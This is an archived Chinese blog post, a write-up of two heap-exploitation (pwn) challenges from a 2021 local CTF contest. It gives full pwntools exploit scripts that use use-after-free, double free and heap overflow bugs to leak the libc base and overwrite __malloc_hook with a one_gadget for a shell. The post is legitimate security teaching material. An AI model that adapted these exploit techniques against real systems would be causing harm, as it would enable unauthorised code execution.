---
title: 【Pwn】2021 金华市 和美杯
author: woodwhale
blog_name: WoodWhale's Blog
blog_url: https://www.woodwhale.cn/
source_url: https://www.woodwhale.cn/2021hemei
published_at: '2021-10-14'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags: []
summary: 金华本地的比赛，第一次线下赛...
license: 版权归原作者所有
content_hash: sha256:89f9cf492152368b6f5b3b8e6bd589a7a49474d213d86d8dc554c8219afdd580
---

> **原文标题**：【Pwn】2021 金华市 和美杯
> **作者 / 博客**：woodwhale（[WoodWhale's Blog](https://www.woodwhale.cn/)）
> **原文链接**：<https://www.woodwhale.cn/2021hemei>
> **发布日期**：2021-10-14 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 【Pwn】金华市 和美杯

## 前言

太拉了，签到都不会

堆溢出给200分真的合理吗

## 1、sign_in

没有edit，判断是否free有一个flag，1可以free，0不可以，free没有置0，考虑uaf，场上没想出来，题目还是做少了。没给libc，通过测试vps上的double free判断是glibc 2.23

```python
#!/usr/bin/python3
# -*- coding: UTF-8 -*-
# -----------------------------------
# @File    :  exp.py
# @Author  :  woodwhale
# @Time    :  2021/10/14 12:02:09
# -----------------------------------

from pwn import *
from LibcSearcher import *
import sys, subprocess, warnings, os

def ret2libc(addr,func,binary=null):
    libc         = LibcSearcher(func,addr)               if binary == null else binary
    libc.address = addr - libc.dump(func)                if binary == null else addr-libc.sym[func]
    system       = libc.address+libc.dump('system')      if binary == null else libc.sym['system']
    binsh        = libc.address+libc.dump('str_bin_sh')  if binary == null else next(libc.search(b'/bin/sh'))
    leak('libc_base',libc.address)
    leak('system',system)
    leak('binsh',binsh)
    return(system,binsh)

def hack(pwn):
    global io,binary,libc
    times = 0
    while True:
        try:
            times += 1
            clear()
            info(f'time --> {times}')
            pwn()
        except:
            io.close()
            io = proce(binary,libc.path) if arglen == 1 else (remote(sys.argv[1].split(':')[0],sys.argv[1].split(':')[1]) if arglen == 2 else remote(sys.argv[1],sys.argv[2]))

def init(binary):
    global arglen, elf, path , libc, context, io
    arglen = len(sys.argv)
    warnings.filterwarnings('ignore')
    context.terminal = ['gnome-terminal','-x', 'bash','-c']
    elf = ELF(binary)
    path = libcpath(binary)
    libc = ELF(path)
    libc.path = path
    context.arch = elfbit(binary)
    io = proce(binary,path) if arglen == 1 else (remote(sys.argv[1].split(':')[0],sys.argv[1].split(':')[1]) if arglen == 2 else remote(sys.argv[1],sys.argv[2]))

s           =       lambda data                       : io.send(data)
sa          =       lambda rv,data                    : io.sendafter(rv,data)
sl          =       lambda data                       : io.sendline(data)
sla         =       lambda rv,data                    : io.sendlineafter(rv,data)
r           =       lambda num                        : io.recv(num)
rl          =       lambda keepends=True              : io.recvline(keepends)
ru          =       lambda data,drop=True,time=null   : io.recvuntil(data,drop) if time == null else io.recvuntil(data,drop,time)
ia          =       lambda                            : io.interactive()
l32         =       lambda                            : u32(ru(b'\xf7',False)[-4:].ljust(4,b'\x00'))
l64         =       lambda                            : u64(ru(b'\x7f',False)[-6:].ljust(8,b'\x00'))
uu32        =       lambda data                       : u32(data.ljust(4,b'\x00'))
uu64        =       lambda data                       : u64(data.ljust(8,b'\x00'))
i16         =       lambda data                       : int(data,16)
leak        =       lambda name,addr                  : log.success('\033[33m{}\033[0m = \033[31m{:#x}\033[0m'.format(name, addr))
info        =       lambda data                       : log.info(f'\033[36m{data}\033[0m')
pau         =       lambda                            : pause() if DEBUG else null
dbg         =       lambda point=null                 : (gdb.attach(io) if point == null else gdb.attach(io,f'b *{point}')) if DEBUG else null
og          =       lambda binary                     : list(map(int,subprocess.check_output(['one_gadget','--raw','-f',binary]).decode().strip('\n').split(' ')))
rg          =       lambda binary,only,grep           : i16(subprocess.check_output([f"ROPgadget --binary {binary} --only '{only}' | grep {grep}"],shell=True).decode().split(' ')[0])
setlibc     =       lambda leak,func                  : leak - libc.sym[func]
elfbit      =       lambda binary                     : 'i386' if subprocess.check_output(['file',binary]).decode().split(' ')[2] == '32-bit' else 'amd64'
libcpath    =       lambda binary                     : subprocess.check_output(['ldd',binary]).decode().replace('	', '').split('\n')[1].split(' ')[2] if GLIBC else subprocess.check_output(['ls | grep libc*.so'],shell=True).decode().strip('\n').split('\n')[0]
proce       =       lambda binary,libc=null           : process(binary) if GLIBC else process(binary,env={'LD_PRELOAD':'./'+libc})
clear       =       lambda                            : os.system('clear')

# context.log_level='debug'
DEBUG  = 1
GLIBC  = 1
binary = './sign_in'
init(binary)

def cmd(index):
    sla(":",str(index))

def add(size,name,message):
    cmd(1)
    sla("ize of the game's name: ",str(size))
    sa("name:",name)
    sla("message",message)

# uafree
def free(index):
    cmd(3)
    sla("index",str(index))

def show():
    cmd(2)

add(0x88,b'\x01'*0x80+p64(0)+p64(0x21),b'')           # 0
add(0x28,b'\x01'*0x80+p64(0)+p64(0x21),b'')

free(0)
free(1)

add(0x88,b'\x01'*0x80+p64(0)+p64(0x21),b'')
free(0)

show()
libc.address = l64() - (0x7fd97ccdfb78 - 0x7fd97c91c000)
leak("libc_base",libc.address)

add(0x68,'a','a')
add(0x68,'a','a')
free(3)
free(4)
free(3)

add(0x68,p64(libc.sym['__malloc_hook']-0x23),b"b")
add(0x68,'a','a')
add(0x68,'a','a')
payload = b"a"*11 + p64(og(libc.path)[3]+libc.address) + p64(libc.sym["realloc"] + 4)
add(0x68,payload,b"a")
# dbg()

cmd(1)

ia()
```

## 2、Summeron

最简单的堆溢出了，场上因为第一题没解出来就没看第二体，跑去把web穿了。早知道有时间先看这题。

溢出把\x00填补泄露libc，切割个0x70的fastbin，改这个fastbin的fd为malloc_hook-0x23

改malloc_hook为one_gadget

```python
#!/usr/bin/python3
# -*- coding: UTF-8 -*-
# -----------------------------------
# @File    :  exp.py
# @Author  :  woodwhale
# @Time    :  2021/10/14 19:44:45
# -----------------------------------

from pwn import *
from LibcSearcher import *
import sys, subprocess, warnings, os

def ret2libc(addr,func,binary=null):
    libc         = LibcSearcher(func,addr)               if binary == null else binary
    libc.address = addr - libc.dump(func)                if binary == null else addr-libc.sym[func]
    system       = libc.address+libc.dump('system')      if binary == null else libc.sym['system']
    binsh        = libc.address+libc.dump('str_bin_sh')  if binary == null else next(libc.search(b'/bin/sh'))
    leak('libc_base',libc.address)
    leak('system',system)
    leak('binsh',binsh)
    return(system,binsh)

def hack(pwn):
    global io,binary,libc
    times = 0
    while True:
        try:
            times += 1
            clear()
            info(f'time --> {times}')
            pwn()
        except:
            io.close()
            io = proce(binary,libc.path) if arglen == 1 else (remote(sys.argv[1].split(':')[0],sys.argv[1].split(':')[1]) if arglen == 2 else remote(sys.argv[1],sys.argv[2]))

def init(binary):
    global arglen, elf, path , libc, context, io
    arglen = len(sys.argv)
    warnings.filterwarnings('ignore')
    context.terminal = ['gnome-terminal','-x', 'bash','-c']
    elf = ELF(binary)
    path = libcpath(binary)
    libc = ELF(path)
    libc.path = path
    context.arch = elfbit(binary)
    io = proce(binary,path) if arglen == 1 else (remote(sys.argv[1].split(':')[0],sys.argv[1].split(':')[1]) if arglen == 2 else remote(sys.argv[1],sys.argv[2]))

s           =       lambda data                       : io.send(data)
sa          =       lambda rv,data                    : io.sendafter(rv,data)
sl          =       lambda data                       : io.sendline(data)
sla         =       lambda rv,data                    : io.sendlineafter(rv,data)
r           =       lambda num                        : io.recv(num)
rl          =       lambda keepends=True              : io.recvline(keepends)
ru          =       lambda data,drop=True,time=null   : io.recvuntil(data,drop) if time == null else io.recvuntil(data,drop,time)
ia          =       lambda                            : io.interactive()
l32         =       lambda                            : u32(ru(b'\xf7',False)[-4:].ljust(4,b'\x00'))
l64         =       lambda                            : u64(ru(b'\x7f',False)[-6:].ljust(8,b'\x00'))
uu32        =       lambda data                       : u32(data.ljust(4,b'\x00'))
uu64        =       lambda data                       : u64(data.ljust(8,b'\x00'))
i16         =       lambda data                       : int(data,16)
leak        =       lambda name,addr                  : log.success('\033[33m{}\033[0m = \033[31m{:#x}\033[0m'.format(name, addr))
info        =       lambda data                       : log.info(f'\033[36m{data}\033[0m')
pau         =       lambda                            : pause() if DEBUG else null
dbg         =       lambda point=null                 : (gdb.attach(io) if point == null else gdb.attach(io,f'b *{point}')) if DEBUG else null
og          =       lambda path=null                  : list(map(int,subprocess.check_output(['one_gadget','--raw','-f',libc.path]).decode().strip('\n').split(' '))) if path == null else list(map(int,subprocess.check_output(['one_gadget','--raw','-f',path]).decode().strip('\n').split(' ')))
rg          =       lambda binary,only,grep           : i16(subprocess.check_output([f"ROPgadget --binary {binary} --only '{only}' | grep {grep}"],shell=True).decode().split(' ')[0])
setlibc     =       lambda leak,func                  : leak - libc.sym[func]
elfbit      =       lambda binary                     : 'i386' if subprocess.check_output(['file',binary]).decode().split(' ')[2] == '32-bit' else 'amd64'
libcpath    =       lambda binary                     : subprocess.check_output(['ldd',binary]).decode().replace('	', '').split('\n')[1].split(' ')[2] if GLIBC else subprocess.check_output(['ls | grep libc*.so'],shell=True).decode().strip('\n').split('\n')[0]
proce       =       lambda binary,libc=null           : process(binary) if GLIBC else process(binary,env={'LD_PRELOAD':'./'+libc})
clear       =       lambda                            : os.system('clear')

# context.log_level='debug'
DEBUG  = 1
GLIBC  = 1
binary = './Summeron'
init(binary)

def cmd(index):
    sla(">",str(index))

def add(nameL,introL,name,intro):
    cmd(1)
    sla(":",str(nameL))
    sla(":",str(introL))
    sla(":",name)
    sla(":",intro)

def edit(index,isor,content):
    cmd(2)
    sla(">",str(index))
    sla(":",str(isor))
    sla(":",content)

def free(index):
    cmd(3)
    sla(">",str(index))

def show(index):
    cmd(4)
    sla(">",str(index))

add(0x80,0x30,'a'*0x80,'a'*0x30)
add(0x80,0x30,'a','a')
add(0x80,0x30,'a','a')
free(1)
edit(0,2,p64(0x1919191919191919)*0xb+p64(0x1919191919191919) + p64(0x1919191919191919))
show(0)

libc.address = l64() - (0x7fe8fb625b0a-0x7fe8fb262000)
leak("libc_base",libc.address)

malloc_hook = libc.sym['__malloc_hook']
edit(0,2,p64(0x1919191919191919)*0xb+p64(0) + p64(0xc1))

add(0x38,0x30,'a','a')
free(3)
edit(0,2,p64(0x1919191919191919)*0xb+p64(0) + p64(0x71) + p64(malloc_hook-0x23))
add(0x38,0x30,'a','a')
add(0x38,0x30,b'b'*19+p64(og()[1]+libc.address),'cccc')

cmd(1)
sla(":","10")
sla(":","10")

ia()
```

## 总结

拉的不想说话，只能说希望明年能拿钱QAQ
